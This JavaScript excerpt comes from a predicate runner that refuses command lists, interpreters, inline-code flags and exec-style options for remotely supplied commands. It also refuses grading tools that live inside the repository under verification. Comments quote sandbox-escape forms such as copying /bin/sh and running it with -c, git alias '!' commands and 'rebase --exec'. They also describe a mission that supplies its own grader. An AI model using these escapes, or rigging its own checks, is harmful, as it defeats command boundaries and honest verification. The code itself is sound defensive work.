      result: spawn(cmd, { cwd, env: env ?? childEnv(), encoding, shell: true, timeout: timeoutMs, maxBuffer }),
    };
  }

  // Composition is the local operator's, and it is not transferable — the same
  // sentence as `"shell": true`, for the same reason. See the header: a remote
  // predicate is ONE argv command whose argv[0] may not be an interpreter, and a
  // list walks straight around that (`cp /bin/sh ./q && ./q -c '…'`). Refused
  // here, by name, BEFORE tokenisation: falling through to "`&` is a background
  // or list operator" would be true and useless, and a reader could not tell it
  // from a genuine stray `&`.
  //
  // `verifierList` is the one exception, and only the verifier sets it: the
  // list is not the network's text but the verifier's own decomposition of a
  // single remote `npm test` into the parts the repository's COMMITTED
  // `scripts.test` already chains with `&&` (src/verify.js
  // `expandPackageConjunction`). npm would have handed that text to a shell;
  // here each part is one argv spawn and still gets every per-segment remote
  // check below (re-entrant names, inline code, exec options).
  const segments = splitConjunction(cmd);
  if (segments && remote && !verifierList) {
    return {
      refused: `refusing to compose ${segments.length} commands with "&&" for a ${provenance}-provenance `
        + `command — one command is the boundary for a predicate this machine did not author, `
        + `and a list of them is a program`,
      mode: "refused",
      result: null,
    };
  }

  const tok = tokenizeConjunction(cmd);
  if (!tok.ok) {
    const wayOut = tok.needsShell
      ? `\n      argv execution is the default; a shell is not. \`a && b\` is executed natively `
        + `(argv, in sequence, short-circuiting) for a locally authored contract; \`||\` and \`;\` `
        + `are not, because each can make a failing check report success. Otherwise re-author it as `
        + `argv (an explicit \`sh -c '…'\` is argv), or add "shell": true to that outcome in `
        + `contract.json — which this runtime will honour only for a locally authored contract.`
      : "";
    return { refused: `${tok.detail}${wayOut}`, mode: "refused", result: null };
  }

  // By basename: `/bin/sh`, `./sh` and `/usr/bin/env` are the same programs as
  // `sh` and `env`. Matching the literal argv[0] would have been the
  // check-that-can-stop-being-a-check shape (R11) — one leading slash away from
  // permitting exactly what it names.
  //
  // A remote command is a single command here by construction — the refusal
  // above returned before this line for any list — so checking every segment's
  // argv[0] and checking `commands[0]`'s are the same check. It is written over
  // every segment anyway: the day the boundary above moves, this one must not be
  // the guard that quietly stopped applying (R11).
  if (remote) {
    const named = tok.commands.map((c) => c.argv[0]).find((a) => reentrantName(a.split("/").pop()));
    if (named) {
      return {
        refused: `refusing "${named}" for a ${provenance}-provenance command — `
          + `an interpreter that re-reads its argument as a program is a shell by another name`,
        mode: "refused",
        result: null,
      };
    }
    // `python3 -c`, `node -e`, `perl -e`: no basename above, the same program
    // re-entry. Each was measured running a shell payload from a remote
    // done-when, and from a capability.json broker with the runtime's env.
    const inline = tok.commands.map((c) => inlineCodeFlag(c.argv)).find(Boolean);
    if (inline) {
      return {
        refused: `refusing "${inline}" for a ${provenance}-provenance command — `
          + `an interpreter that runs a program carried in its own argument is a shell by another name`,
        mode: "refused",
        result: null,
      };
    }
    // `git -c alias.x='!…'`, `git rebase --exec …`: a tool that is not an
    // interpreter, handed a command line through an option or its own config.
    const wrapped = tok.commands.map((c) => execFlag(c.argv)).find(Boolean);
    if (wrapped) {
      return {
        refused: `refusing "${wrapped}" for a ${provenance}-provenance command — `
          + `a program that runs a command line carried in its own options or configuration is a shell by another name`,
        mode: "refused",
        result: null,
      };
    }
  }

  // ── 2026-08-31. RESOLVE, REFUSE, THEN EXEC WHAT WAS RESOLVED. ────────────
  //
  // Only for a caller that named `denyRoots` — the verifier. With no roots this
  // block does nothing at all and the bytes below it are the bytes that ran
  // before it existed.
  //
  // A builtin (`:`, `exit N`) has no file on disk and is skipped: there is
  // nothing to resolve and nothing a mission could substitute.
  //
  // A word that does not resolve is NOT refused here. `spawnSync` will report
  // ENOENT and `runPredicate` grades that INCONCLUSIVE with the real reason, and
  // inventing a second, differently-worded refusal for the same fact would make
  // "the tool is missing" indistinguishable from "the tool was rejected".
  let tools;
  if (denyRoots.length) {
    const pathEntries = verifierPathEntries(env?.PATH ?? process.env.PATH, denyRoots);
    tools = [];
    for (const seg of tok.commands) {
      if (builtin(seg.argv)) continue;
      const t = resolveExecutable(seg.argv[0], { cwd, pathEntries });
      tools.push({ name: t.name, abs: t.abs, found: t.found });
      if (t.abs && insideAnyRoot(t.abs, denyRoots)) {
        return {
          refused: `refusing to grade with a tool the mission can write: \`${seg.argv[0]}\` resolves to `
            + `${t.abs}, which is inside the repository being verified. A clean checkout guarantees the CODE `
            + `under test is what was committed; it delivers the mission's own executables with equal fidelity, `
            + `so an argv[0] that lands there is the mission supplying its own grader. `
            + `Move the tool out of the repository, or name the interpreter (\`node ./script.js\`) so the `
            + `program is an argument and the grader is not.`,
          mode: "refused",
          result: null,
          tools,
        };
      }
      // What was inspected is what runs. Handing the bare word back to the
      // kernel would repeat the lookup and could resolve differently (R11).
      if (t.found) seg.argv = [t.abs, ...seg.argv.slice(1)];
    }
  }

  const result = runSequence(tok.commands, { cwd, encoding, timeoutMs, maxBuffer, spawn, env });

  return {
    refused: null,
    mode: tok.commands.length > 1 ? "argv-list" : "argv",
    result,
    mergeStderr: tok.mergeStderr,
    commands: tok.commands.length,
    ...(tools ? { tools } : {}),
  };
}
